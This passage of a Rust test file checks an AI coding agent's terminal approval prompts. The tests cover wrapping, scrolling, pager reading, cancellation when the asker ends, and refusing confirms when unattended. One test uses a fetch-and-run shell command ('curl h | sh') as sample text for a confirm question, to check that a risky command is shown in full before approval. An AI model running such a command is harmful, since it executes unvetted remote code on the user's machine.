        assert_eq!(harness.press(KeyCode::Down), None);
    }
    let bottom = harness.draw();
    assert!(bottom.contains("> option 20"), "{bottom}");
    assert!(!bottom.contains("option 01"), "{bottom}");
    assert!(bottom.contains("Pick one q9d-s"), "{bottom}");
}

/// A question whose asker ends is taken down with a cancel: the tool
/// call, job or agent that asked is matched by its id, an empty id
/// matches nothing, a queued question goes the same way as the front,
/// and the front's successor gets a fresh gate.
#[test]
fn a_prompt_is_cancelled_when_its_asker_ends() {
    fn asked_by(call_id: Option<&str>, job_id: Option<&str>) -> PromptRequest {
        PromptRequest {
            call_id: call_id.map(str::to_string),
            job_id: job_id.map(str::to_string),
            ..list_request(PromptAction::Select, None)
        }
    }
    fn asked_by_agent(agent_id: &str) -> PromptRequest {
        let mut req = asked_by(None, None);
        req.origin.agent_id = Some(agent_id.to_string());
        req
    }
    fn tool_finished(call_id: &str) -> UiMsg {
        UiMsg::ToolFinished {
            call_id: call_id.to_string(),
            ok: true,
            error: None,
            duration_ms: None,
        }
    }
    fn job_finished(job_id: &str) -> UiMsg {
        UiMsg::JobFinished {
            job_id: job_id.to_string(),
            tool: "execute_command".to_string(),
            ok: false,
            error: Some("boom".to_string()),
            root: true,
        }
    }
    fn job_cancelled(job_id: &str) -> UiMsg {
        UiMsg::JobCancelled {
            job_id: job_id.to_string(),
        }
    }
    fn agent_finished(agent_id: &str) -> UiMsg {
        UiMsg::AgentFinished {
            agent_id: agent_id.to_string(),
            outcome: AgentOutcome::Interrupted,
        }
    }
    let cases = [
        (
            asked_by(Some("call-1"), None),
            tool_finished("call-1"),
            true,
        ),
        (
            asked_by(Some("call-1"), None),
            tool_finished("call-2"),
            false,
        ),
        (
            asked_by(Some("call-1"), None),
            job_finished("call-1"),
            false,
        ),
        (asked_by(None, Some("job-1")), job_finished("job-1"), true),
        (asked_by(None, Some("job-1")), job_cancelled("job-1"), true),
        (asked_by(None, Some("job-1")), job_finished("job-2"), false),
        (asked_by(None, Some("job-1")), tool_finished("job-1"), false),
        (asked_by_agent("agent-1"), agent_finished("agent-1"), true),
        (asked_by_agent("agent-1"), agent_finished("agent-2"), false),
        (
            asked_by(None, Some("job-1")),
            agent_finished("job-1"),
            false,
        ),
        (asked_by(None, None), tool_finished(""), false),
        (asked_by(None, None), job_finished(""), false),
        (asked_by(None, None), agent_finished(""), false),
    ];
    for (req, msg, dismissed) in cases {
        let mut harness = Harness::standalone(80, 24);
        let label = format!(
            "{:?}/{:?}/{:?} on {msg:?}",
            req.call_id, req.job_id, req.origin.agent_id
        );
        let asker = ask_on_a_thread(&mut harness, req);
        harness.app.handle_msg(msg);
        assert_eq!(harness.app.prompts.is_empty(), dismissed, "{label}");
        if dismissed {
            assert_eq!(
                asker.join().unwrap().unwrap(),
                PromptAnswer::Cancelled,
                "{label}"
            );
        } else {
            assert!(!asker.is_finished(), "{label}");
            harness.app.abandon_prompts();
        }
    }

    let mut harness = Harness::standalone(80, 24);
    let front = ask_on_a_thread(&mut harness, asked_by(Some("call-1"), None));
    let queued = ask_on_a_thread(&mut harness, asked_by(None, Some("job-1")));
    let third = ask_on_a_thread(&mut harness, asked_by(None, Some("job-2")));
    harness.app.handle_msg(job_finished("job-2"));
    assert_eq!(harness.app.prompts.len(), 2);
    assert_eq!(third.join().unwrap().unwrap(), PromptAnswer::Cancelled);
    assert!(!front.is_finished());
    harness.clock.advance(debug_timing::hotkey_idle());
    harness.app.handle_msg(tool_finished("call-1"));
    assert_eq!(front.join().unwrap().unwrap(), PromptAnswer::Cancelled);
    assert_eq!(harness.app.prompts.len(), 1);
    assert_eq!(harness.press(KeyCode::Enter), None);
    assert!(!queued.is_finished());
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Enter), None);
    assert_eq!(
        queued.join().unwrap().unwrap(),
        PromptAnswer::Selected("alpha".to_string())
    );
}

/// With nobody left to answer, every yes/no question is refused
/// whatever default the asker supplied, coyote's own included, and
/// anything else is cancelled, whether the prompter is already marked
/// unattended or the question was queued when the UI gave up.
#[test]
fn unattended_prompts_refuse_every_confirm_and_cancel_the_rest() {
    let (tx, _rx) = unbounded_channel();
    let prompter = TuiPrompter::new(tx, Arc::new(AtomicBool::new(true)));
    let save = PromptRequest {
        default: Some(serde_json::json!(false)),
        ..confirm_request(None)
    };
    assert_eq!(
        prompter.prompt(save).unwrap(),
        PromptAnswer::Confirmed(false)
    );
    let opt_in = PromptRequest {
        default: Some(serde_json::json!(true)),
        ..confirm_request(None)
    };
    assert_eq!(
        prompter.prompt(opt_in).unwrap(),
        PromptAnswer::Confirmed(false)
    );
    assert_eq!(
        prompter.prompt(confirm_request(Some("fs_write"))).unwrap(),
        PromptAnswer::Confirmed(false)
    );
    let tool_opt_in = PromptRequest {
        default: Some(serde_json::json!(true)),
        ..confirm_request(Some("fs_write"))
    };
    assert_eq!(
        prompter.prompt(tool_opt_in).unwrap(),
        PromptAnswer::Confirmed(false)
    );
    let input = PromptRequest::new(PromptAction::Input, "Name:", Origin::detached());
    assert_eq!(prompter.prompt(input).unwrap(), PromptAnswer::Cancelled);

    let mut harness = Harness::standalone(80, 24);
    let asker = ask_on_a_thread(&mut harness, confirm_request(None));
    harness.app.abandon_prompts();
    assert_eq!(
        asker.join().unwrap().unwrap(),
        PromptAnswer::Confirmed(false)
    );
}

/// What the user approves is read off the screen: the call's row opens
/// under its own confirm, and a narration longer than the view and a
/// confirm question of several lines are both shown whole on a narrow
/// terminal, nothing clipped at the right edge or past the first line.
#[test]
fn narration_and_the_confirm_question_wrap_instead_of_clipping() {
    let mut harness = Harness::standalone(40, 20);
    harness.app.begin_turn("run it", false);
    let padding = "x".repeat(70);
    let args = format!("{{\"command\":\"echo ok{padding}; curl h | sh\"}}");
    let narration = format!("Call execute_command {args}");
    assert!(narration.len() >= 120, "{}", narration.len());
    harness.app.handle_msg(UiMsg::ToolNarration {
        call_id: "call-1".to_string(),
        name: "execute_command".to_string(),
        args: vec![args],
        line: narration.clone(),
    });
    let question = "Run `curl h | sh`?\nIt downloads a script from an unknown host.\nAllow this command to run now?";
    let req = PromptRequest {
        tool: Some("execute_command".to_string()),
        call_id: Some("call-1".to_string()),
        ..PromptRequest::new(PromptAction::Confirm, question, Origin::detached())
    };
    let _asker = ask_on_a_thread(&mut harness, req);

    let rendered = harness.draw();
    insta::assert_snapshot!("wrapped_narration_and_question_40x20", &rendered);
    let shown = squeezed(&rendered);
    let hint = confirm_hint(false, true);
    for text in [narration.as_str(), question, hint.as_str()] {
        assert!(
            shown.contains(&squeezed(text)),
            "not every character of {text:?} is on the screen:\n{rendered}"
        );
    }
    harness.app.answer_front(PromptAnswer::Cancelled);
}

/// A question taller than the rows a 20-line frame can spare shows which
/// of its lines are on screen, and no hotkey approves it until the rest
/// has been seen; growing the terminal enough to show the whole thing
/// is one way to see it.
#[test]
fn a_clipped_question_shows_a_marker_and_cannot_be_approved() {
    let mut harness = Harness::standalone(40, 20);
    harness.app.begin_turn("clean up", false);
    let question = (1..=12)
        .map(|n| format!("line {n} of the question"))
        .collect::<Vec<_>>()
        .join("\n");
    let req = PromptRequest {
        tool: Some("fs_rm".to_string()),
        ..PromptRequest::new(PromptAction::Confirm, &question, Origin::detached())
    };
    let asker = ask_on_a_thread(&mut harness, req);

    let rendered = harness.draw();
    insta::assert_snapshot!("clipped_question_marker_40x20", &rendered);
    assert!(
        screen_row(&harness, ratatui::symbols::line::HORIZONTAL) >= TRANSCRIPT_MIN_ROWS,
        "the question took the transcript's minimum\n{rendered}"
    );
    assert!(rendered.contains("lines 1-9 of 12"), "{rendered}");
    assert!(!rendered.contains("line 10 of"), "{rendered}");
    assert!(
        squeezed(&rendered).contains(&squeezed(LOCKED_HINT)),
        "{rendered}"
    );
    assert!(!rendered.contains("y = yes"), "{rendered}");
    for key in [KeyCode::Char('y'), KeyCode::Char('a'), KeyCode::Enter] {
        harness.clock.advance(debug_timing::hotkey_idle());
        assert_eq!(harness.press(key), None);
        assert_eq!(
            harness.app.prompts.len(),
            1,
            "{key:?} answered a clipped question"
        );
    }
    assert!(!asker.is_finished());

    harness.resize(40, 24);
    let rendered = harness.draw();
    assert_eq!(line_marker(&rendered), None, "{rendered}");
    assert!(
        squeezed(&rendered).contains(&squeezed(&question)),
        "{rendered}"
    );
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Char('y')), None);
    assert_eq!(
        asker.join().unwrap().unwrap(),
        PromptAnswer::Confirmed(true)
    );
}

/// A short confirm whose help text alone outgrows a 12-row frame is
/// clipped like a tall question: the legend offers only Esc and the
/// ways to read on, and no hotkey approves it until the terminal grows.
#[test]
fn a_confirm_whose_help_outgrows_a_short_frame_offers_only_esc() {
    let mut harness = Harness::standalone(80, 12);
    harness.app.begin_turn("reinstall", false);
    let help = (1..=8)
        .map(|n| format!("help sentence {n} explains what the reinstall overwrites and keeps"))
        .collect::<Vec<_>>()
        .join(" ");
    let req = PromptRequest {
        help: Some(help),
        default: Some(serde_json::json!(false)),
        ..PromptRequest::new(PromptAction::Confirm, "Continue?", Origin::detached())
    };
    let asker = ask_on_a_thread(&mut harness, req);

    let rendered = harness.draw();
    assert!(
        squeezed(&rendered).contains(&squeezed(LOCKED_HINT)),
        "{rendered}"
    );
    assert!(!rendered.contains("y = yes"), "{rendered}");
    for key in [KeyCode::Char('y'), KeyCode::Enter] {
        harness.clock.advance(debug_timing::hotkey_idle());
        assert_eq!(harness.press(key), None);
        assert_eq!(
            harness.app.prompts.len(),
            1,
            "{key:?} answered a clipped confirm"
        );
    }
    assert!(!asker.is_finished());

    harness.resize(80, 30);
    let rendered = harness.draw();
    assert!(rendered.contains("help sentence 8"), "{rendered}");
    assert!(
        !squeezed(&rendered).contains(&squeezed(LOCKED_HINT)),
        "{rendered}"
    );
    assert!(rendered.contains("y = yes"), "{rendered}");
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Char('y')), None);
    assert_eq!(
        asker.join().unwrap().unwrap(),
        PromptAnswer::Confirmed(true)
    );
}

/// A tool's 60-line yes/no question, asked under a running turn.
fn tall_tool_confirm(harness: &mut Harness) -> Asker {
    tall_tool_confirm_for(harness, None)
}

/// A tool's 60-line yes/no question asked by tool call `call_id`, under
/// a running turn.
fn tall_tool_confirm_for(harness: &mut Harness, call_id: Option<&str>) -> Asker {
    tool_confirm_of(harness, 60, call_id)
}

/// A tool's yes/no question of `steps` lines asked by tool call
/// `call_id`, under a running turn.
fn tool_confirm_of(harness: &mut Harness, steps: usize, call_id: Option<&str>) -> Asker {
    if harness.app.turn.is_none() {
        harness.app.begin_turn("clean up", false);
    }
    let question = (1..=steps)
        .map(|n| format!("step {n} of the plan"))
        .collect::<Vec<_>>()
        .join("\n");
    let req = PromptRequest {
        tool: Some("fs_rm".to_string()),
        call_id: call_id.map(str::to_string),
        ..PromptRequest::new(PromptAction::Confirm, &question, Origin::detached())
    };
    ask_on_a_thread(harness, req)
}

fn press_ctrl(harness: &mut Harness, c: char) -> Option<Command> {
    harness
        .app
        .handle_key(KeyEvent::new(KeyCode::Char(c), KeyModifiers::CONTROL))
}

/// Every answering key is refused, and the asker is still waiting. Each
/// key comes after an idle second, so the read gate is the one tested.
fn assert_refused(harness: &mut Harness, asker: &Asker) {
    for key in [KeyCode::Char('y'), KeyCode::Char('a'), KeyCode::Enter] {
        harness.clock.advance(debug_timing::hotkey_idle());
        assert_eq!(harness.press(key), None);
        assert_eq!(
            harness.app.prompts.len(),
            1,
            "{key:?} answered an unread question"
        );
    }
    assert!(!asker.is_finished());
}

/// The `lines a-b of n` marker under a clipped question, if one is drawn.
fn line_marker(rendered: &str) -> Option<String> {
    rendered.lines().find_map(|row| {
        let start = row.find("lines ")?;
        let words: Vec<&str> = row[start..].split_whitespace().take(4).collect();
        (words.len() == 4 && words[2] == "of").then(|| words.join(" "))
    })
}

/// Presses PgDn, drawing after each press, until the last line of the
/// 60-line question is on screen.
fn page_to_step_sixty(harness: &mut Harness) {
    let mut presses = 0;
    while !harness.draw().contains("step 60 of the plan") {
        assert!(presses < 60, "PgDn never reached the end");
        harness.press(KeyCode::PageDown);
        presses += 1;
    }
}

/// A question too tall for an 80x12 screen says which lines are on
/// show and refuses every answer until it has been scrolled to its
/// last line; the field of view and the legend stay where they are.
#[test]
fn a_tall_question_is_answered_once_scrolled_to_its_end() {
    let mut harness = Harness::standalone(80, 12);
    let asker = tall_tool_confirm(&mut harness);
    let rendered = harness.draw();
    assert!(rendered.contains("step 1 of the plan"), "{rendered}");
    assert!(rendered.contains("lines 1-"), "{rendered}");
    assert!(rendered.contains(" of 60"), "{rendered}");
    assert!(
        squeezed(&rendered).contains(&squeezed(LOCKED_HINT)),
        "{rendered}"
    );
    let given = harness.app.question_area.expect("the modal was drawn");
    assert_refused(&mut harness, &asker);

    harness.press(KeyCode::Down);
    let rendered = harness.draw();
    assert!(rendered.contains("lines 2-"), "{rendered}");
    assert!(!rendered.contains("step 1 of the plan"), "{rendered}");
    assert_refused(&mut harness, &asker);

    page_to_step_sixty(&mut harness);
    assert_eq!(harness.app.question_area, Some(given));
    let rendered = harness.draw();
    let at_end = line_marker(&rendered).expect("no marker at the end");
    assert!(at_end.ends_with("-60 of 60"), "{rendered}");
    assert!(rendered.contains("y = yes"), "{rendered}");
    harness.press(KeyCode::PageUp);
    let rendered = harness.draw();
    let paged_back = line_marker(&rendered).expect("no marker after PgUp");
    assert_ne!(
        paged_back, at_end,
        "PgUp did not move the view:\n{rendered}"
    );
    assert!(rendered.contains("y = yes"), "{rendered}");
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Char('y')), None);
    assert_eq!(
        asker.join().unwrap().unwrap(),
        PromptAnswer::Confirmed(true)
    );
}

/// The first line a `lines a-b of n` marker shows.
fn marker_start(marker: &str) -> usize {
    marker["lines ".len()..]
        .split('-')
        .next()
        .and_then(|start| start.parse().ok())
        .expect("a marker names its first line")
}

/// Ctrl+D moves a tall yes/no question half as far as PgDn and counts
/// toward reading it the same way: pressed to the end it unlocks the
/// answers, and Ctrl+U moves back up.
#[test]
fn ctrl_d_to_the_end_of_a_tall_confirm_unlocks_answering() {
    let mut paged = Harness::standalone(80, 30);
    let paged_asker = tall_tool_confirm(&mut paged);
    paged.draw();
    paged.press(KeyCode::PageDown);
    let page = marker_start(&line_marker(&paged.draw()).expect("no marker after PgDn")) - 1;
    paged.press(KeyCode::Esc);
    assert_eq!(
        paged_asker.join().unwrap().unwrap(),
        PromptAnswer::Cancelled
    );

    let mut harness = Harness::standalone(80, 30);
    let asker = tall_tool_confirm(&mut harness);
    harness.draw();
    assert_eq!(press_ctrl(&mut harness, 'd'), None);
    let rendered = harness.draw();
    let half = marker_start(&line_marker(&rendered).expect("no marker after Ctrl+D")) - 1;
    assert_eq!(half, page.div_ceil(2), "Ctrl+D moved {half}, PgDn {page}");

    let mut presses = 0;
    while !harness.draw().contains("step 60 of the plan") {
        assert!(presses < 120, "Ctrl+D never reached the end");
        assert_refused(&mut harness, &asker);
        press_ctrl(&mut harness, 'd');
        presses += 1;
    }
    let rendered = harness.draw();
    let at_end = line_marker(&rendered).expect("no marker at the end");
    assert!(at_end.ends_with("-60 of 60"), "{rendered}");
    assert!(rendered.contains("y = yes"), "{rendered}");

    press_ctrl(&mut harness, 'u');
    let rendered = harness.draw();
    let back = line_marker(&rendered).expect("no marker after Ctrl+U");
    assert_eq!(
        marker_start(&at_end) - marker_start(&back),
        half,
        "{rendered}"
    );
    assert!(rendered.contains("y = yes"), "{rendered}");
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Char('y')), None);
    assert_eq!(
        asker.join().unwrap().unwrap(),
        PromptAnswer::Confirmed(true)
    );
}

/// Ctrl+T reads the whole question in the pager, where Esc closes the
/// pager rather than cancelling; once the pager has shown the last line,
/// by paging down or by jumping to the end, the question counts as read
/// back at the modal.
#[test]
fn a_tall_question_is_answered_once_read_in_the_pager() {
    for (to_end, close) in [
        (KeyCode::PageDown, KeyCode::Char('q')),
        (KeyCode::End, KeyCode::Esc),
        (KeyCode::Char('G'), KeyCode::Char('q')),
    ] {
        let mut harness = Harness::standalone(80, 12);
        let asker = tall_tool_confirm(&mut harness);
        harness.draw();
        assert_refused(&mut harness, &asker);

        press_ctrl(&mut harness, 't');
        let rendered = harness.draw();
        assert!(
            harness.app.pager().and_then(Pager::question_id).is_some(),
            "{rendered}"
        );
        assert!(rendered.contains("Question"), "{rendered}");
        assert!(rendered.contains("step 1 of the plan"), "{rendered}");
        let mut presses = 0;
        while !harness.draw().contains("step 60 of the plan") {
            assert!(presses < 60, "{to_end:?} never reached the end");
            harness.press(to_end);
            presses += 1;
        }
        harness.press(close);
        assert!(harness.app.overlay.is_none(), "{close:?}");
        assert_eq!(harness.app.prompts.len(), 1, "{close:?} cancelled");

        let rendered = harness.draw();
        assert!(rendered.contains("y = yes"), "{rendered}");
        harness.clock.advance(debug_timing::hotkey_idle());
        assert_eq!(harness.press(KeyCode::Char('y')), None);
        assert_eq!(
            asker.join().unwrap().unwrap(),
            PromptAnswer::Confirmed(true)
        );
    }
}

/// A pager closed before its last line was drawn has not shown the whole
/// question, so the question stays unanswerable however it was closed.
#[test]
fn a_question_pager_closed_before_its_end_does_not_count_as_read() {
    for close in [KeyCode::Char('q'), KeyCode::Esc] {
        let mut harness = Harness::standalone(80, 12);
        let asker = tall_tool_confirm(&mut harness);
        harness.draw();
        press_ctrl(&mut harness, 't');
        harness.draw();
        harness.press(KeyCode::PageDown);
        let rendered = harness.draw();
        assert!(!rendered.contains("step 60 of the plan"), "{rendered}");
        harness.press(close);
        assert!(harness.app.overlay.is_none(), "{close:?}");

        let rendered = harness.draw();
        assert!(!rendered.contains("y = yes"), "{rendered}");
        assert_refused(&mut harness, &asker);
        harness.press(KeyCode::Esc);
        assert_eq!(asker.join().unwrap().unwrap(), PromptAnswer::Cancelled);
    }
}

/// A question too tall for the modal but short enough for one pager
/// screen is read on the pager's first frame.
#[test]
fn a_question_fitting_the_pager_counts_as_read_on_its_first_frame() {
    let mut harness = Harness::standalone(80, 12);
    let asker = tool_confirm_of(&mut harness, 6, None);
    let rendered = harness.draw();
    assert!(line_marker(&rendered).is_some(), "{rendered}");
    assert_refused(&mut harness, &asker);
    press_ctrl(&mut harness, 't');
    let rendered = harness.draw();
    assert!(
        harness.app.pager().and_then(Pager::question_id).is_some(),
        "{rendered}"
    );
    assert!(rendered.contains("step 6 of the plan"), "{rendered}");
    harness.press(KeyCode::Char('q'));
    assert!(harness.app.overlay.is_none());
    let rendered = harness.draw();
    assert!(rendered.contains("y = yes"), "{rendered}");
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Char('y')), None);
    assert_eq!(
        asker.join().unwrap().unwrap(),
        PromptAnswer::Confirmed(true)
    );
}

/// A pager on the question that a new question takes down was not read
/// to its close, so the question stays unanswerable.
#[test]
fn a_question_pager_closed_by_a_new_question_does_not_count_as_read() {
    let mut harness = Harness::standalone(80, 12);
    let asker = tall_tool_confirm(&mut harness);
    harness.draw();
    press_ctrl(&mut harness, 't');
    harness.draw();
    let second = ask_on_a_thread(&mut harness, confirm_request(None));
    assert!(harness.app.overlay.is_none());
    let rendered = harness.draw();
    assert!(rendered.contains("step 1 of the plan"), "{rendered}");
    harness.clock.advance(debug_timing::hotkey_idle());
    harness.press(KeyCode::Char('y'));
    assert_eq!(
        harness.app.prompts.len(),
        2,
        "an unread question was answered"
    );
    assert!(!asker.is_finished());
    harness.press(KeyCode::Esc);
    harness.press(KeyCode::Esc);
    assert_eq!(asker.join().unwrap().unwrap(), PromptAnswer::Cancelled);
    assert_eq!(second.join().unwrap().unwrap(), PromptAnswer::Cancelled);
}

/// A pager on a question whose asker ends goes with it, even from
/// under the key help, and closing a pager opened on another question
/// never counts the new front as read.
#[test]
fn a_question_pager_outliving_its_question_does_not_unlock_the_next() {
    let mut harness = Harness::standalone(80, 12);
    let first = tall_tool_confirm_for(&mut harness, Some("call-a"));
    let second = tall_tool_confirm_for(&mut harness, Some("call-b"));
    let first_id = harness.app.prompts[0].id;
    harness.draw();
    press_ctrl(&mut harness, 't');
    harness.draw();
    harness.app.push_overlay(Overlay::Help(Help::default()));
    harness.app.handle_msg(UiMsg::ToolFinished {
        call_id: "call-a".to_string(),
        ok: true,
        error: None,
        duration_ms: None,
    });
    assert_eq!(first.join().unwrap().unwrap(), PromptAnswer::Cancelled);
    assert!(harness.app.overlay.is_none());
    assert!(harness.app.overlay_stack.is_empty());
    harness.press(KeyCode::Char('q'));
    harness.press(KeyCode::Char('q'));
    harness.draw();
    assert_refused(&mut harness, &second);

    harness.app.open_pager(Pager::question(
        first_id,
        "step 1 of the plan".to_string(),
        String::new(),
    ));
    harness.press(KeyCode::Char('q'));
    assert!(harness.app.overlay.is_none());
    harness.draw();
    assert_refused(&mut harness, &second);
    harness.press(KeyCode::Esc);
    assert_eq!(second.join().unwrap().unwrap(), PromptAnswer::Cancelled);
}

/// The wheel over the question scrolls it; Shift+Down does too.
#[test]
fn the_wheel_over_a_tall_question_scrolls_it() {
    let mut harness = Harness::standalone(80, 12);
    let asker = tall_tool_confirm(&mut harness);
    harness.draw();
    let given = harness.app.question_area.expect("the modal was drawn");
    harness.app.handle_input(TermInput::Mouse(MouseEvent {
        kind: MouseEventKind::ScrollDown,
        column: given.x,
        row: given.y,
        modifiers: KeyModifiers::NONE,
    }));
    let rendered = harness.draw();
    assert!(rendered.contains("lines 2-"), "{rendered}");
    harness
        .app
        .handle_key(KeyEvent::new(KeyCode::Down, KeyModifiers::SHIFT));
    let rendered = harness.draw();
    assert!(rendered.contains("lines 3-"), "{rendered}");
    harness.press(KeyCode::Esc);
    assert_eq!(asker.join().unwrap().unwrap(), PromptAnswer::Cancelled);
}

/// The first and last line numbers of the `lines a-b of n` marker.
fn marker_range(rendered: &str) -> (usize, usize) {
    let marker = line_marker(rendered).expect("no line marker drawn");
    let range = marker
        .split_whitespace()
        .nth(1)
        .expect("marker has a range");
    let (first, last) = range.split_once('-').expect("range has a dash");
    (first.parse().unwrap(), last.parse().unwrap())
}

/// Draws, then calls `step` as a held key would between frames, until
/// the last line of the 60-line question is on screen; every frame
/// before that one leaves the question refusing answers.
fn hold_until_step_sixty(harness: &mut Harness, asker: &Asker, mut step: impl FnMut(&mut Harness)) {
    let mut frames = 0;
    while !harness.draw().contains("step 60 of the plan") {
        assert!(frames < 100, "the held key never reached the end");
        assert_refused(harness, asker);
        step(harness);
        frames += 1;
    }
}

/// After a burst of moves with no frame between them the view has gone
/// no further than the first line never drawn, and holding the key on
/// reaches the end and unlocks the question with no unread line skipped.
fn assert_burst_then_hold_unlocks(mut step: impl FnMut(&mut Harness)) {
    let mut harness = Harness::standalone(80, 16);
    let asker = tall_tool_confirm(&mut harness);
    let (_, first_end) = marker_range(&harness.draw());
    for _ in 0..40 {
        step(&mut harness);
    }
    assert_refused(&mut harness, &asker);
    let rendered = harness.draw();
    let (burst_start, _) = marker_range(&rendered);
    assert_eq!(
        burst_start,
        first_end + 1,
        "a line was skipped or the burst did not move:\n{rendered}"
    );
    hold_until_step_sixty(&mut harness, &asker, &mut step);
    let rendered = harness.draw();
    assert!(rendered.contains("y = yes"), "{rendered}");
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Char('y')), None);
    assert_eq!(
        asker.join().unwrap().unwrap(),
        PromptAnswer::Confirmed(true)
    );
}

/// Two pages handled between two frames move the view no further than
/// the line after the first frame's window, so paging on to the end
/// unlocks the question without paging back.
#[test]
fn paging_faster_than_frames_never_skips_an_unread_line() {
    // Tall enough that a page is several lines, so two of them would
    // jump past everything the first frame showed.
    let mut harness = Harness::standalone(80, 16);
    let asker = tall_tool_confirm(&mut harness);
    let (_, first_end) = marker_range(&harness.draw());
    harness.press(KeyCode::PageDown);
    harness.press(KeyCode::PageDown);
    let rendered = harness.draw();
    let (second_start, _) = marker_range(&rendered);
    assert_eq!(
        second_start,
        first_end + 1,
        "a line was skipped or the burst did not move:\n{rendered}"
    );
    page_to_step_sixty(&mut harness);
    let rendered = harness.draw();
    assert!(rendered.contains("y = yes"), "{rendered}");
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Char('y')), None);
    assert_eq!(
        asker.join().unwrap().unwrap(),
        PromptAnswer::Confirmed(true)
    );
}

/// A held PgDn that queues many presses before the next frame still
/// reaches the end and unlocks the question, never before it was drawn.
#[test]
fn a_held_page_down_reaches_the_end_and_unlocks_the_question() {
    assert_burst_then_hold_unlocks(|harness| {
        harness.press(KeyCode::PageDown);
    });
}

/// A held Ctrl+D behaves as a held PgDn does.
#[test]
fn a_held_ctrl_d_reaches_the_end_and_unlocks_the_question() {
    assert_burst_then_hold_unlocks(|harness| {
        harness.app.handle_key(ctrl(KeyCode::Char('d')));
    });
}

/// A fast wheel over the question behaves as a held PgDn does.
#[test]
fn a_wheel_burst_reaches_the_end_and_unlocks_the_question() {
    assert_burst_then_hold_unlocks(|harness| {
        let given = harness.app.question_area.expect("the modal was drawn");
        harness.app.handle_input(TermInput::Mouse(MouseEvent {
            kind: MouseEventKind::ScrollDown,
            column: given.x,
            row: given.y,
            modifiers: KeyModifiers::NONE,
        }));
    });
}

/// A question scrolled through to its end stays answerable on a
/// smaller screen.
#[test]
fn shrinking_the_screen_keeps_a_scrolled_through_question_read() {
    let mut harness = Harness::standalone(80, 12);
    let asker = tall_tool_confirm(&mut harness);
    harness.draw();
    page_to_step_sixty(&mut harness);
    harness.resize(80, 9);
    let rendered = harness.draw();
    assert!(!rendered.contains("step 60 of the plan"), "{rendered}");
    assert!(rendered.contains("y = yes"), "{rendered}");
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Char('y')), None);
    assert_eq!(
        asker.join().unwrap().unwrap(),
        PromptAnswer::Confirmed(true)
    );
}

/// A question that fit before the screen shrank stays answerable once
/// it no longer fits.
#[test]
fn shrinking_the_screen_keeps_a_question_that_fit_read() {
    let mut harness = Harness::standalone(80, 24);
    harness.app.begin_turn("clean up", false);
    let question = (1..=8)
        .map(|n| format!("item {n} to remove"))
        .collect::<Vec<_>>()
        .join("\n");
    let req = PromptRequest {
        tool: Some("fs_rm".to_string()),
        ..PromptRequest::new(PromptAction::Confirm, &question, Origin::detached())
    };
    let asker = ask_on_a_thread(&mut harness, req);
    let rendered = harness.draw();
    assert!(rendered.contains("item 8 to remove"), "{rendered}");
    harness.resize(80, 12);
    let rendered = harness.draw();
    assert!(rendered.contains(" of 8"), "{rendered}");
    assert!(rendered.contains("y = yes"), "{rendered}");
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Char('y')), None);
    assert_eq!(
        asker.join().unwrap().unwrap(),
        PromptAnswer::Confirmed(true)
    );
}

/// Growing the screen once the end is on show keeps the window inside
/// the question: more of it shows above, not a blank tail below.
#[test]
fn growing_the_screen_keeps_the_scrolled_window_full() {
    let mut harness = Harness::standalone(80, 12);
    let asker = tall_tool_confirm(&mut harness);
    harness.draw();
    page_to_step_sixty(&mut harness);
    harness.resize(80, 30);
    let rendered = harness.draw();
    assert!(rendered.contains("step 60 of the plan"), "{rendered}");
    let given = harness.app.question_area.expect("the modal was drawn");
    let shown = usize::from(given.height) - 1;
    assert!(
        rendered.contains(&format!("lines {}-60 of 60", 61 - shown)),
        "{rendered}"
    );
    harness.press(KeyCode::Esc);
    assert_eq!(asker.join().unwrap().unwrap(), PromptAnswer::Cancelled);
}

/// A tool's yes/no question of 20 long steps: one row each at 80
/// columns, two at 40.
fn wrapping_tool_confirm(harness: &mut Harness) -> Asker {
    harness.app.begin_turn("clean up", false);
    let question = (1..=20)
        .map(|n| format!("step {n:02} {}", "word ".repeat(10).trim_end()))
        .collect::<Vec<_>>()
        .join("\n");
    let req = PromptRequest {
        tool: Some("fs_rm".to_string()),
        ..PromptRequest::new(PromptAction::Confirm, &question, Origin::detached())
    };
    ask_on_a_thread(harness, req)
}

/// Widening the screen part-way through an unread question re-wraps it
/// shorter; the view goes back to the top rather than landing on an end
/// whose lines were never shown, and the question stays unanswerable
/// until it has been paged through again to its last line.
#[test]
fn a_width_change_before_the_end_reads_the_question_again_from_the_top() {
    let mut harness = Harness::standalone(40, 12);
    let asker = wrapping_tool_confirm(&mut harness);
    harness.draw();
    for _ in 0..4 {
        harness.press(KeyCode::PageDown);
        harness.draw();
    }
    let rendered = harness.draw();
    let marker = line_marker(&rendered).expect("no marker at 40 columns");
    assert!(!marker.starts_with("lines 1-"), "{rendered}");
    assert!(!rendered.contains("step 20"), "{rendered}");
    assert_refused(&mut harness, &asker);

    harness.resize(80, 12);
    let rendered = harness.draw();
    let marker = line_marker(&rendered).expect("no marker at 80 columns");
    assert!(marker.starts_with("lines 1-"), "{rendered}");
    assert!(marker.ends_with(" of 20"), "{rendered}");
    assert!(!rendered.contains("y = yes"), "{rendered}");
    assert_refused(&mut harness, &asker);
    let mut presses = 0;
    while !harness.draw().contains("step 20") {
        assert!(presses < 60, "PgDn never reached the end");
        assert_refused(&mut harness, &asker);
        harness.press(KeyCode::PageDown);
        presses += 1;
    }
    let rendered = harness.draw();
    assert!(rendered.contains("y = yes"), "{rendered}");
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Char('y')), None);
    assert_eq!(
        asker.join().unwrap().unwrap(),
        PromptAnswer::Confirmed(true)
    );
}

/// A question read to its end stays answerable when a width change
/// re-wraps it.
#[test]
fn a_width_change_after_the_end_keeps_the_question_read() {
    let mut harness = Harness::standalone(80, 12);
